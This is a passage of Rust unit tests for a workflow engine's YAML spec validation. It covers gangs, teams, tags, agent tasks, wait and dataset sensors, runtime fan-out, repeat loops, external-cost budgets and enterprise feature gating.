            "name: g\ntasks:\n  - name: t\n    command: [\"true\"]\n    gang: { size: 2 }\n    max_attempts: 3\n",
            "name: g\ntasks:\n  - name: t\n    command: [\"true\"]\n    gang: { size: 2 }\n    repeat: { until: \"{{ output }} == done\", max_iterations: 3 }\n",
            "name: g\nresult_from: t\ntasks:\n  - name: t\n    command: [\"true\"]\n    gang: { size: 2 }\n",
        ] {
            assert!(DagGraph::from_yaml(bad).is_err(), "must reject: {bad}");
        }

        assert!(validate_runner_class("etl").is_ok());
        assert!(validate_runner_class("ml_training-2").is_ok());
        assert!(validate_runner_class("").is_err());
        assert!(validate_runner_class(&"x".repeat(65)).is_err());
        assert!(validate_runner_class("ETL").is_err());
        assert!(validate_runner_class("a,b").is_err());
        assert!(validate_runner_class("other").is_err(), "'other' is reserved");
        let err = DagGraph::from_yaml(
            "name: w\nrunner_class: other\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .err()
        .expect("spec-level 'other' must be rejected")
        .to_string();
        assert!(err.contains("reserved"), "spec-level 'other' rejected: {err}");
    }

    /// A run's team is the one its workflow names, filled from its
    /// parameters, or `default`; a name that is not a team's is refused.
    #[test]
    fn a_run_s_team_is_its_workflow_s() {
        let y = |head: &str| format!("name: w\n{head}tasks:\n  - {{ name: a, command: [\"true\"] }}\n");
        assert_eq!(DagGraph::from_yaml(&y("")).unwrap().spec.team(), DEFAULT_TEAM);
        assert_eq!(DagGraph::from_yaml(&y("team: data\n")).unwrap().spec.team(), "data");
        let shared = y("parameters: { owner: data }\nteam: \"{{ owner }}\"\n");
        assert_eq!(DagGraph::from_yaml(&shared).unwrap().spec.team(), "data");
        let ml = BTreeMap::from([("owner".to_string(), "ml".to_string())]);
        assert_eq!(
            DagGraph::from_yaml_with_params(&shared, &ml).unwrap().spec.team(),
            "ml",
            "the run's own parameters"
        );
        for bad in ["team: \"a b\"\n", "team: \"\"\n", "team: \"{{ nobody }}\"\n"] {
            let err = DagGraph::from_yaml(&y(bad)).err().unwrap().to_string();
            assert!(err.contains("team"), "{bad}: {err}");
        }
    }

    #[test]
    fn workflow_tags_parse_and_validate() {
        // Valid tags round-trip onto the spec.
        let dag = DagGraph::from_yaml(
            "name: w\ntags: [etl, prod, team.data]\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .unwrap();
        assert_eq!(dag.spec.tags, vec!["etl", "prod", "team.data"]);

        // Charset is enforced (a comma would break the URL/filter contract).
        assert!(validate_tag("etl").is_ok());
        assert!(validate_tag("team.data-1").is_ok());
        assert!(validate_tag("").is_err());
        assert!(validate_tag(&"x".repeat(65)).is_err());
        assert!(validate_tag("a b").is_err());
        assert!(validate_tag("a,b").is_err());

        // An invalid tag fails validation at spec load.
        let err = DagGraph::from_yaml(
            "name: w\ntags: [\"bad tag\"]\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .err()
        .expect("invalid tag must be rejected")
        .to_string();
        assert!(err.contains("tag"), "invalid tag rejected: {err}");
    }

    #[test]
    fn subworkflow_trigger_validation() {
        // A valid trigger: type: workflow with a target and no command.
        let dag = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: t, type: workflow, workflow: child }\n",
        )
        .unwrap();
        let t = dag.spec.tasks.iter().find(|t| t.name == "t").unwrap();
        assert!(t.is_workflow());
        assert_eq!(t.workflow.as_deref(), Some("child"));

        // type: workflow without a target is rejected.
        let err = DagGraph::from_yaml("name: p\ntasks:\n  - { name: t, type: workflow }\n")
            .err()
            .expect("missing workflow target must be rejected")
            .to_string();
        assert!(err.contains("workflow"), "target required: {err}");

        // `workflow:` on a non-workflow task is rejected.
        let err = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: t, command: [\"true\"], workflow: child }\n",
        )
        .err()
        .expect("workflow field on an ordinary task must be rejected")
        .to_string();
        assert!(err.contains("workflow"), "misplaced workflow field: {err}");

        // A trigger must not also carry a command.
        let err = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: t, type: workflow, workflow: c, command: [\"true\"] }\n",
        )
        .err()
        .expect("a trigger with a command must be rejected")
        .to_string();
        assert!(err.contains("command"), "trigger command rejected: {err}");
    }

    #[test]
    fn a_message_to_an_agent_is_validated_and_templated() {
        let yaml = "name: p\nparameters: { ticket: T-1 }\ntasks:\n  - name: ask\n    type: agent\n    \
                    agent: { name: triage, key: \"t-{{ ticket }}\", message: { ticket: \"{{ ticket }}\", n: 2, tags: [\"{{ ticket }}\"] } }\n";
        let dag = DagGraph::from_yaml(yaml).unwrap();
        let task = &dag.spec.tasks[0];
        assert!(task.is_agent() && task.runs_no_command());
        let call = task.agent.as_ref().unwrap();
        assert_eq!(call.key.as_deref(), Some("t-T-1"), "the key is templated");
        assert_eq!(call.message, serde_json::json!({"ticket": "T-1", "n": 2, "tags": ["T-1"]}), "and every string of the message");

        let refused = |yaml: &str| DagGraph::from_yaml(yaml).err().expect("refused").to_string();
        let err = refused("name: p\ntasks:\n  - { name: a, type: agent }\n");
        assert!(err.contains("no `agent:` block"), "{err}");
        let err = refused("name: p\ntasks:\n  - { name: a, command: [\"true\"], agent: { name: t, message: hi } }\n");
        assert!(err.contains("is not `type: agent`"), "{err}");
        let err = refused("name: p\ntasks:\n  - { name: a, type: agent, command: [\"true\"], agent: { name: t, message: hi } }\n");
        assert!(err.contains("cannot set a `command`"), "{err}");
        let err = refused("name: p\ntasks:\n  - { name: a, type: agent, agent: { name: Triage, message: hi } }\n");
        assert!(err.contains("agent.name"), "{err}");
        let err = refused(
            "name: p\ntasks:\n  - { name: a, type: agent, agent: { name: t, message: hi }, repeat: { until: \"{{ output }} == x\", max_iterations: 2 } }\n",
        );
        assert!(err.contains("cannot `repeat:`"), "{err}");
        let err = refused("name: p\ntasks:\n  - { name: a, type: agent, agent: { name: t, message: hi, model: x } }\n");
        assert!(err.contains("unknown field `model`"), "{err}");
        let err = refused("name: p\ntasks:\n  - { name: a, type: agent, agent: { name: t } }\n");
        assert!(err.contains("message"), "a message is required: {err}");

        // A key whose template names no value is refused, not taken as
        // written: every run would share the conversation of that literal key.
        let err = refused(
            "name: p\nparameters: { ticket: T-1 }\ntasks:\n  - { name: a, type: agent, agent: { name: t, key: \"t-{{ tiket }}\", message: hi } }\n",
        );
        assert!(err.contains("agent.key 't-{{ tiket }}' references a parameter that has no value"), "{err}");
        let err = refused("name: p\ntasks:\n  - { name: a, type: agent, agent: { name: t, key: \"{{ item }}\", message: hi } }\n");
        assert!(err.contains("agent.key"), "no fan-out, no item: {err}");
        // A fan-out's item is a value: each instance has its own key.
        let dag = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: a, type: agent, with_items: [x, y], agent: { name: t, key: \"k-{{ item }}\", message: hi } }\n",
        )
        .unwrap();
        let keys: Vec<_> = dag.spec.tasks.iter().filter_map(|t| t.agent.as_ref()?.key.clone()).collect();
        assert_eq!(keys, ["k-x", "k-y"]);
    }

    #[test]
    fn wait_sensor_validation() {
        // Valid: `for` and `until`.
        let dag = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { for: 30s } }\n",
        )
        .unwrap();
        assert!(dag.spec.tasks[0].is_wait());
        DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { until: \"2030-01-01T00:00:00Z\" } }\n",
        )
        .unwrap();

        // Neither / both / missing block are rejected.
        assert!(DagGraph::from_yaml("name: p\ntasks:\n  - { name: w, type: wait, wait: {} }\n").is_err());
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { for: 1s, until: \"2030-01-01T00:00:00Z\" } }\n"
        )
        .is_err());
        assert!(DagGraph::from_yaml("name: p\ntasks:\n  - { name: w, type: wait }\n").is_err());

        // Valid: `url` HTTP sensor (#27 follow-on).
        let dag = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { url: \"https://example.com/ready\" } }\n",
        )
        .unwrap();
        assert_eq!(
            dag.spec.tasks[0].wait.as_ref().unwrap().url.as_deref(),
            Some("https://example.com/ready")
        );

        // A non-http(s) `url` is rejected.
        let err = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { url: \"ftp://example.com\" } }\n",
        )
        .err()
        .expect("non-http url must be rejected")
        .to_string();
        assert!(err.contains("http"), "url scheme rejected: {err}");

        // `url` combined with `for`/`until` violates exactly-one.
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { url: \"https://x/y\", for: 1s } }\n"
        )
        .is_err());

        // `wait:` on a non-wait task, and a wait task with a command, are rejected.
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, command: [\"true\"], wait: { for: 1s } }\n"
        )
        .is_err());
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { for: 1s }, command: [\"true\"] }\n"
        )
        .is_err());
    }

    /// Dataset spec surface: `produces:` on tasks, the `wait.dataset` sensor,
    /// and `on_datasets:` triggers — plus the composition feature gate.
    #[test]
    fn dataset_spec_validation() {
        // Valid: produces on a command task; templates at expansion elsewhere.
        let dag = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: t, command: [\"true\"], produces: [\"s3://lake/orders\"] }\n",
        )
        .unwrap();
        assert_eq!(dag.spec.tasks[0].produces, vec!["s3://lake/orders"]);

        // Invalid URIs and duplicates are rejected.
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: t, command: [\"true\"], produces: [\"has space\"] }\n"
        )
        .is_err());
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: t, command: [\"true\"], produces: [\"a://b\", \"a://b\"] }\n"
        )
        .is_err());

        // produces on a non-command task (its success bypasses the worker
        // result path) is rejected rather than silently dropped.
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { for: 1s }, produces: [\"a://b\"] }\n"
        )
        .is_err());

        // Dataset sensor: valid alone, counted in the exactly-one-of rule.
        let dag = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { dataset: \"s3://lake/orders\" } }\n",
        )
        .unwrap();
        assert_eq!(
            dag.spec.tasks[0].wait.as_ref().unwrap().dataset.as_deref(),
            Some("s3://lake/orders")
        );
        assert!(DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: w, type: wait, wait: { dataset: \"a://b\", for: 1s } }\n"
        )
        .is_err());

        // Single-dataset trigger: fine in every edition.
        let dag = DagGraph::from_yaml(
            "name: p\non_datasets: [\"s3://lake/orders\"]\ntasks:\n  - { name: t, command: [\"true\"] }\n",
        )
        .unwrap();
        assert_eq!(dag.spec.on_datasets, vec!["s3://lake/orders"]);

        // Duplicate subscriptions and a bad mode are rejected everywhere.
        assert!(DagGraph::from_yaml(
            "name: p\non_datasets: [\"a://b\", \"a://b\"]\ntasks:\n  - { name: t, command: [\"true\"] }\n"
        )
        .is_err());
        assert!(DagGraph::from_yaml(
            "name: p\non_datasets: [\"a://b\"]\ndatasets_mode: sometimes\ntasks:\n  - { name: t, command: [\"true\"] }\n"
        )
        .is_err());
        // datasets_mode without subscriptions is meaningless.
        assert!(DagGraph::from_yaml(
            "name: p\ndatasets_mode: any\ntasks:\n  - { name: t, command: [\"true\"] }\n"
        )
        .is_err());

        // Composition (multi-dataset + datasets_mode) used to be refused here
        // in the open build. It is accepted in EVERY build now, and this
        // assertion is deliberately not `cfg`-split: the gate is gone, not
        // moved, so an open build and an enterprise build must agree.
        //
        // Restoring the gate would put a race on the paid line. The fallback it
        // used to recommend — one upstream on the trigger, the other on a
        // `wait: { dataset: … }` sensor — stamps the sensor's cursor at park
        // time, so an upstream that landed before the run started never
        // satisfies it. `all` is the only construct that gets that case right.
        let multi = "name: p\non_datasets: [\"a://b\", \"a://c\"]\ndatasets_mode: all\ntasks:\n  - { name: t, command: [\"true\"] }\n";
        let dag = DagGraph::from_yaml(multi).expect("multi-dataset composition is open");
        assert_eq!(dag.spec.on_datasets.len(), 2);
        assert_eq!(dag.spec.datasets_mode.as_deref(), Some("all"));
        // `any` over several datasets is open too — the gate covered both.
        let any = "name: p\non_datasets: [\"a://b\", \"a://c\"]\ntasks:\n  - { name: t, command: [\"true\"] }\n";
        assert!(DagGraph::from_yaml(any).is_ok(), "multi-dataset any-of is open");
    }

    /// The sweep-side subscription extraction reads raw specs without expansion.
    #[test]
    fn dataset_subscriptions_extraction() {
        assert_eq!(
            dataset_subscriptions("name: p\non_datasets: [\"a://b\"]\ntasks: []\n").unwrap(),
            Some((vec!["a://b".to_string()], "any".to_string()))
        );
        assert_eq!(
            dataset_subscriptions(
                "name: p\non_datasets: [\"a://b\", \"a://c\"]\ndatasets_mode: all\ntasks: []\n"
            )
            .unwrap(),
            Some((
                vec!["a://b".to_string(), "a://c".to_string()],
                "all".to_string()
            ))
        );
        // No subscriptions → None; a spec that does not parse here is an
        // error, and not the same: one a newer engine reads may have a key
        // this one refuses, and still subscribe.
        assert_eq!(dataset_subscriptions("name: p\ntasks: []\n").unwrap(), None);
        assert!(dataset_subscriptions("{{ not yaml").is_err());
        let newer = "name: p\non_datasets: [\"a://b\"]\ntasks:\n  - name: t\n    \
                     command: [\"true\"]\n    env_from: [{ name: X, task: a, read: last_line, \
                     trim: true }]\n";
        assert!(dataset_subscriptions(newer).is_err());
    }

    #[test]
    fn run_timeout_zero_is_rejected() {
        let err = DagGraph::from_yaml(
            "name: w\nrun_timeout_secs: 0\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .err()
        .expect("run_timeout_secs=0 must be rejected")
        .to_string();
        assert!(err.contains("run_timeout_secs=0"), "got: {err}");
    }

    /// A runtime fan-out reads an upstream task's output, so the producer has
    /// to be a dependency — not as a nicety, but because otherwise the number
    /// of instances depends on scheduling order. Same rule a runtime `when:`
    /// output reference already carries; this one needs it more, because
    /// `when:` only decides whether a task runs and this decides how many of
    /// it there are.
    #[test]
    fn a_runtime_fan_out_must_depend_on_the_task_it_reads() {
        let ok = DagGraph::from_yaml(
            "name: w\ntasks:\n\
             \x20 - { name: list, command: [\"ls\"] }\n\
             \x20 - { name: use, command: [\"x\"], depends_on: [list], with_output_of: list }\n",
        );
        assert!(ok.is_ok(), "a dependency is a valid producer: {:?}", ok.err());

        let err = DagGraph::from_yaml(
            "name: w\ntasks:\n\
             \x20 - { name: list, command: [\"ls\"] }\n\
             \x20 - { name: use, command: [\"x\"], with_output_of: list }\n",
        )
        .err()
        .expect("a producer that is not a dependency must be refused")
        .to_string();
        assert!(err.contains("depends_on"), "the error says how to fix it: {err}");

        let err = DagGraph::from_yaml(
            "name: w\ntasks:\n\
             \x20 - { name: use, command: [\"x\"], with_output_of: ghost }\n",
        )
        .err()
        .expect("an unknown producer must be refused")
        .to_string();
        assert!(err.contains("unknown task 'ghost'"), "got: {err}");
    }

    /// The shapes a runtime fan-out cannot take. Each of these would otherwise
    /// be a spec that submits cleanly and then does something other than what
    /// it says — the failure mode every guard in this file exists for.
    #[test]
    fn a_runtime_fan_out_is_refused_where_it_could_not_work() {
        let cases: [(&str, &str, &str); 4] = [
            // Two fan-out sources: one resolved at submit, one mid-run.
            (
                "one source",
                "  - { name: list, command: [\"ls\"] }\n  - { name: use, command: [\"x\"], depends_on: [list], with_output_of: list, with_items: [1, 2] }",
                "one source",
            ),
            // A call is replaced by the template's tasks; its own fields go
            // with it, so there would be no row to fan out.
            (
                "template call",
                "  - { name: list, command: [\"ls\"] }\n  - { name: use, template: t, depends_on: [list], with_output_of: list }",
                "template",
            ),
            // A gang's size has to be known before it is claimed.
            (
                "gang",
                "  - { name: list, command: [\"ls\"] }\n  - { name: use, command: [\"x\"], depends_on: [list], with_output_of: list, gang: { size: 2 } }",
                "gang",
            ),
            // Nothing to substitute `{{ item }}` into.
            (
                "wait sensor",
                "  - { name: list, command: [\"ls\"] }\n  - { name: use, type: wait, wait: { for: 5m }, depends_on: [list], with_output_of: list }",
                "with_output_of",
            ),
        ];
        for (what, tasks, needle) in cases {
            let yaml = format!(
                "name: w\ntemplates:\n  - name: t\n    tasks:\n      - {{ name: inner, command: [\"true\"] }}\ntasks:\n{tasks}\n"
            );
            let err = DagGraph::from_yaml(&yaml)
                .err()
                .unwrap_or_else(|| panic!("with_output_of on a {what} must be rejected"))
                .to_string();
            assert!(err.contains(needle), "{what}: the error should name it, got: {err}");
        }
    }

    /// `repeat:` is evaluated only where an executor's result comes back. Every
    /// other task kind succeeds through a sweep that never consults it, so a
    /// `repeat:` there used to be a silent no-op — the workflow read as a loop
    /// and ran once. Saying no out loud is the only honest answer until the
    /// sweep paths learn the operator.
    #[test]
    fn repeat_is_rejected_on_task_kinds_that_never_evaluate_it() {
        let cases = [
            ("wait", "  - { name: a, type: wait, wait: { for: 5m }, repeat: { until: \"{{ output }} == done\", max_iterations: 3 } }"),
            ("approval", "  - { name: a, type: approval, repeat: { until: \"{{ output }} == done\", max_iterations: 3 } }"),
        ];
        for (kind, task) in cases {
            let err = DagGraph::from_yaml(&format!("name: w\ntasks:\n{task}\n"))
                .err()
                .unwrap_or_else(|| panic!("repeat on type: {kind} must be rejected"))
                .to_string();
            assert!(
                err.contains("repeat") && err.contains(kind),
                "the error should name both the operator and the kind, got: {err}"
            );
        }
    }

    #[test]
    fn a_satisfied_condition_ends_the_loop() {
        let rep = RepeatSpec {
            until: "{{ output }} == done".into(),
            max_iterations: 5,
            delay_secs: 0,
        };
        assert_eq!(rep.decide("done", 1), RepeatDecision::Done);
        // Trimmed before comparison — a command's output almost always ends in
        // a newline, and a loop that never matched because of one would be
        // maddening to debug.
        assert_eq!(rep.decide("done\n", 3), RepeatDecision::Done);
    }

    #[test]
    fn an_unsatisfied_condition_asks_for_another_iteration() {
        let rep = RepeatSpec {
            until: "{{ output }} == done".into(),
            max_iterations: 5,
            delay_secs: 7,
        };
        assert_eq!(rep.decide("continue", 1), RepeatDecision::Again { delay_secs: 7 });
        assert_eq!(rep.decide("continue", 4), RepeatDecision::Again { delay_secs: 7 });
    }

    /// Running out of iterations is a **failure**. A condition that never came
    /// true is an error, and calling it success hands the next task a result
    /// the loop never reached.
    #[test]
    fn exhausting_the_iterations_fails_and_says_what_it_last_saw() {
        let rep = RepeatSpec {
            until: "{{ output }} == done".into(),
            max_iterations: 5,
            delay_secs: 0,
        };
        let RepeatDecision::Fail { reason } = rep.decide("still going", 5) else {
            panic!("the last iteration must fail, not repeat forever");
        };
        assert!(reason.contains("not satisfied after 5 iterations"), "got: {reason}");
        assert!(reason.contains("still going"), "the last output has to be in the reason");
    }

    /// A condition the grammar cannot evaluate fails the task rather than
    /// looping until the budget runs out — the spec is wrong, and thirty-nine
    /// more attempts will not make it right.
    #[test]
    fn an_unevaluable_condition_fails_immediately() {
        let rep = RepeatSpec {
            until: "{{ output }} >< done".into(),
            max_iterations: 40,
            delay_secs: 0,
        };
        let d = rep.decide("anything", 1);
        assert!(
            matches!(&d, RepeatDecision::Fail { reason } if reason.contains("failed to evaluate")),
            "got: {d:?}"
        );
    }

    /// A trigger's `arguments` survive expansion — they are the child run's
    /// parameters, and the child does not exist until dispatch.
    #[test]
    fn sub_workflow_arguments_survive_expansion_and_resolve_the_callers_scope() {
        let g = DagGraph::from_yaml(
            "name: p\nparameters: { conversation: c-42 }\ntasks:\n  - { name: turn, type: workflow, workflow: agent-turn, arguments: { conversation: \"{{ conversation }}\", fixed: literal } }\n",
        )
        .expect("arguments on a trigger are allowed");
        let args = &g.spec.tasks[0].arguments;
        assert_eq!(
            args.get("conversation").map(String::as_str),
            Some("c-42"),
            "the caller's scope resolves, or a trigger could only pass constants"
        );
        assert_eq!(args.get("fixed").map(String::as_str), Some("literal"));
    }

    /// A template's arguments are consumed inline, so nothing survives on the
    /// leaf — the two callees share a field, not a lifetime.
    #[test]
    fn template_arguments_do_not_survive_expansion() {
        let g = DagGraph::from_yaml(
            "name: p\ntemplates:\n  - name: say\n    parameters: { who: world }\n    tasks:\n      - { name: hello, command: [\"echo\", \"{{ who }}\"] }\ntasks:\n  - { name: greet, template: say, arguments: { who: dagron } }\n",
        )
        .expect("a template call expands");
        assert!(
            g.spec.tasks.iter().all(|t| t.arguments.is_empty()),
            "a template's arguments are consumed, not carried"
        );
    }

    // ── budget.external_cost ────────────────────────────────────────────────

    const DEFER: &str = "defer: { kind: spark-k8s }";

    /// The ceiling bounds a plain count of submissions when nobody declares a
    /// unit cost — `defer.cost` defaults to 1.
    #[test]
    fn the_external_ceiling_counts_submissions_by_default() {
        let yaml = format!(
            "name: p\nbudget: {{ external_cost: 2 }}\ntasks:\n  \
             - {{ name: a, command: [x], {DEFER} }}\n  \
             - {{ name: b, command: [x], {DEFER} }}\n"
        );
        DagGraph::from_yaml(&yaml).expect("two submits against a ceiling of two is admitted");

        let over = format!(
            "name: p\nbudget: {{ external_cost: 2 }}\ntasks:\n  \
             - {{ name: a, command: [x], {DEFER} }}\n  \
             - {{ name: b, command: [x], {DEFER} }}\n  \
             - {{ name: c, command: [x], {DEFER} }}\n"
        );
        let err = DagGraph::from_yaml(&over).err().expect("three is over");
        let b = err
            .downcast_ref::<crate::models::ExternalBudgetExceeded>()
            .expect("typed, so the API can answer 400 rather than calling it a parse error");
        assert_eq!(b.planned, 3);
        assert_eq!(b.deferred_tasks, 3);
        assert_eq!(b.max, 2);
    }

    /// A declared unit cost is what makes the field a *cost* rather than a
    /// count: two expensive jobs can exceed a ceiling fifty cheap ones fit under.
    #[test]
    fn a_declared_unit_cost_is_summed_not_counted() {
        let yaml = "name: p\nbudget: { external_cost: 100 }\ntasks:\n  \
             - { name: big,      command: [x], defer: { kind: spark-k8s, cost: 60 } }\n  \
             - { name: also_big, command: [x], defer: { kind: spark-k8s, cost: 60 } }\n";
        let err = DagGraph::from_yaml(yaml).err().expect("120 > 100");
        let b = err.downcast_ref::<crate::models::ExternalBudgetExceeded>().expect("typed");
        assert_eq!(b.planned, 120, "summed, not counted");
        assert_eq!(b.deferred_tasks, 2, "and it says how many jobs made up that sum");
    }

    /// Only deferred tasks count. A run of a thousand `echo`s spends nothing
    /// externally and must not be refused by a ceiling on external work.
    #[test]
    fn ordinary_tasks_do_not_consume_the_external_ceiling() {
        let yaml = "name: p\nbudget: { external_cost: 1 }\ntasks:\n  \
             - { name: a, command: [x] }\n  \
             - { name: b, command: [x] }\n  \
             - { name: c, command: [x], defer: { kind: spark-k8s } }\n";
        DagGraph::from_yaml(yaml).expect("local work is free of this ceiling");
    }

    /// The amplification the ceiling exists to stop.
    ///
    /// One `gang:` spec becomes `size` rows and each one submits. Counting the
    /// spec once would admit a run against a ceiling of 2 while launching 20
    /// remote jobs — which is the whole failure mode, not an edge case. The
    /// task-count budget is gang-aware for exactly this reason and this must
    /// match it.
    #[test]
    fn a_gang_costs_its_size_not_one() {
        let yaml = "name: p\nbudget: { external_cost: 2 }\ntasks:\n  \
             - { name: fan, command: [x], gang: { size: 10 }, defer: { kind: spark-k8s } }\n";
        let err = DagGraph::from_yaml(yaml).err().expect("ten submits is over a ceiling of two");
        let b = err.downcast_ref::<crate::models::ExternalBudgetExceeded>().expect("typed");
        assert_eq!(b.planned, 10, "size rows, not one spec");
        assert_eq!(b.deferred_tasks, 10);
    }

    /// And the unit cost multiplies across the gang, rather than applying once.
    #[test]
    fn a_gangs_unit_cost_multiplies_across_its_rows() {
        let yaml = "name: p\nbudget: { external_cost: 100 }\ntasks:\n  \
             - { name: fan, command: [x], gang: { size: 4 }, defer: { kind: spark-k8s, cost: 30 } }\n";
        let err = DagGraph::from_yaml(yaml).err().expect("4 x 30 = 120 > 100");
        let b = err.downcast_ref::<crate::models::ExternalBudgetExceeded>().expect("typed");
        assert_eq!(b.planned, 120);
    }

    #[test]
    fn an_external_ceiling_of_zero_is_refused_as_meaningless() {
        let err = DagGraph::from_yaml("name: p\nbudget: { external_cost: 0 }\ntasks:\n  - { name: a, command: [x] }\n")
            .err()
            .expect("zero is not a ceiling, it is a contradiction")
            .to_string();
        assert!(err.contains("external_cost=0"), "{err}");
    }

    /// Cost *attribution* — reconciling a real vendor invoice — is the gated
    /// capability. The declared ceiling above is not, and the signpost has to
    /// say so: otherwise the refusal reads as "budgets are Enterprise", which is
    /// the opposite of the rule that a guardrail you set for yourself is never
    /// the thing sold.
    #[cfg(not(feature = "enterprise"))]
    #[test]
    fn attribution_is_gated_and_the_signpost_names_the_open_ceiling() {
        use crate::metrics::{signpost_hits, SignpostGate};
        // The counter is process-wide and tests run in parallel, so a rise of
        // at least one, not an exact count.
        let before = signpost_hits(SignpostGate::ExternalCostAttribution);
        let err = DagGraph::from_yaml(
            "name: p\nbudget: { external_cost_attribution: true }\ntasks:\n  - { name: a, command: [x] }\n",
        )
        .err()
        .expect("attribution is not in this build")
        .to_string();
        assert!(err.contains("not in this build"), "names the gap: {err}");
        assert!(
            err.contains("#what-this-build-does-not-do"),
            "links the anchor: {err}"
        );
        assert!(
            err.contains("external_cost"),
            "names the OPEN ceiling, so the refusal is not read as 'budgets are paid': {err}"
        );
        assert!(err.contains("`pool:`"), "names the other open bound: {err}");
        assert!(
            signpost_hits(SignpostGate::ExternalCostAttribution) > before,
            "the refusal is counted"
        );
        assert!(err.contains("docs/EXTERNAL_JOBS.md"), "names the open doc: {err}");
        assert!(err.contains("dagron_engine::Seams"), "names the seam: {err}");
    }

    /// An enterprise build accepts it — the gate is a gate, not a removal.
    #[cfg(feature = "enterprise")]
    #[test]
    fn attribution_is_accepted_where_it_ships() {
        DagGraph::from_yaml(
            "name: p\nbudget: { external_cost_attribution: true }\ntasks:\n  - { name: a, command: [x] }\n",
        )
        .expect("an enterprise build accepts attribution");
    }

    /// A token budget is the meter's, which this build does not keep: refused,
    /// counted, and pointed at what bounds a run here.
    #[cfg(not(feature = "enterprise"))]
    #[test]
    fn a_token_budget_is_gated_and_the_signpost_names_what_holds_a_run_here() {
        use crate::metrics::{signpost_hits, SignpostGate};
        let before = signpost_hits(SignpostGate::TokenBudget);
        let err = DagGraph::from_yaml(
            "name: p\nbudget: { tokens: 1000 }\ntasks:\n  - { name: a, command: [x], tokens: 100 }\n",
        )
        .err()
        .expect("a token budget is not in this build")
        .to_string();
        assert!(err.contains("not in this build"), "names the gap: {err}");
        assert!(
            err.contains("#what-this-build-does-not-do"),
            "links the anchor: {err}"
        );
        assert!(
            err.contains("budget: { tasks: N }"),
            "names the open bound: {err}"
        );
        assert!(
            signpost_hits(SignpostGate::TokenBudget) > before,
            "the refusal is counted"
        );
        // What a task may spend is a declaration, and open.
        DagGraph::from_yaml("name: p\ntasks:\n  - { name: a, command: [x], tokens: 100 }\n")
            .expect("tokens: alone is accepted");
    }

    /// Where the meter is kept: a budget, and a task reserving what it alone
    /// could never be given, said at creation.
    #[cfg(feature = "enterprise")]
    #[test]
    fn a_token_budget_is_accepted_where_it_ships_and_a_task_must_fit_it() {
        let dag = DagGraph::from_yaml(
            "name: p\nbudget: { tokens: 1000 }\ntasks:\n  - { name: a, command: [x], tokens: 100 }\n",
        )
        .expect("an enterprise build accepts a token budget");
        assert_eq!(dag.spec.budget.as_ref().and_then(|b| b.tokens), Some(1000));
        let err = DagGraph::from_yaml(
            "name: p\nbudget: { tokens: 50 }\ntasks:\n  - { name: a, command: [x], tokens: 100 }\n",
        )
        .err()
        .expect("a task reserving more than the budget")
        .to_string();
        assert!(
            err.contains("task 'a'") && err.contains("budget.tokens=50"),
            "{err}"
        );
        assert!(DagGraph::from_yaml(
            "name: p\nbudget: { tokens: 0 }\ntasks:\n  - { name: a, command: [x] }\n"
        )
        .is_err());
        let err = DagGraph::from_yaml(&format!(
            "name: p\nbudget: {{ tokens: {} }}\ntasks:\n  - {{ name: a, command: [x] }}\n",
            crate::tokens::MOST + 1
        ))
        .err()
        .expect("a budget past what the meter counts")
        .to_string();
        assert!(err.contains("expected at most"), "{err}");
    }

    /// `tokens:` is a command's, at least one, and no more than the meter counts.
    #[test]
    fn tokens_are_a_command_tasks_and_at_least_one() {
        let err =
            DagGraph::from_yaml("name: p\ntasks:\n  - { name: a, command: [x], tokens: 0 }\n")
                .err()
                .expect("zero")
                .to_string();
        assert!(err.contains("tokens=0"), "{err}");
        let err = DagGraph::from_yaml(&format!(
            "name: p\ntasks:\n  - {{ name: a, command: [x], tokens: {} }}\n",
            crate::tokens::MOST + 1
        ))
        .err()
        .expect("more than the meter counts")
        .to_string();
        assert!(err.contains("expected at most"), "{err}");
        let err = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: a, type: approval, approvers: [ops], tokens: 10 }\n",
        )
        .err()
        .expect("an approval spends none")
        .to_string();
        assert!(err.contains("cannot have `tokens:`"), "{err}");
    }

    /// `arguments` with nothing to pass them to is a mistake, and a silent one
    /// if it is allowed through: the values look configured and go nowhere.
    #[test]
    fn arguments_with_no_callee_are_rejected() {
        let err = DagGraph::from_yaml(
            "name: p\ntasks:\n  - { name: a, command: [\"true\"], arguments: { x: \"1\" } }\n",
        )
        .err()
        .expect("arguments on a plain command task must be rejected")
        .to_string();
        assert!(err.contains("`arguments`"), "got: {err}");
    }

    /// The durable agent loop: a sub-workflow trigger that repeats. Each
    /// iteration is a child run, which is what makes a conversation
    /// inspectable turn by turn.
    #[test]
    fn repeat_is_allowed_on_a_sub_workflow_trigger() {
        let g = DagGraph::from_yaml(
            "name: conversation\ntasks:\n  - { name: turn, type: workflow, workflow: agent-turn, repeat: { until: \"{{ output }} == done\", max_iterations: 40 } }\n",
        )
        .expect("a loop over child runs is the whole point");
        assert!(g.spec.tasks[0].repeat.is_some());
        assert!(g.spec.tasks[0].is_workflow());
    }

    #[test]
    fn repeat_is_still_allowed_on_an_ordinary_command_task() {
        DagGraph::from_yaml(
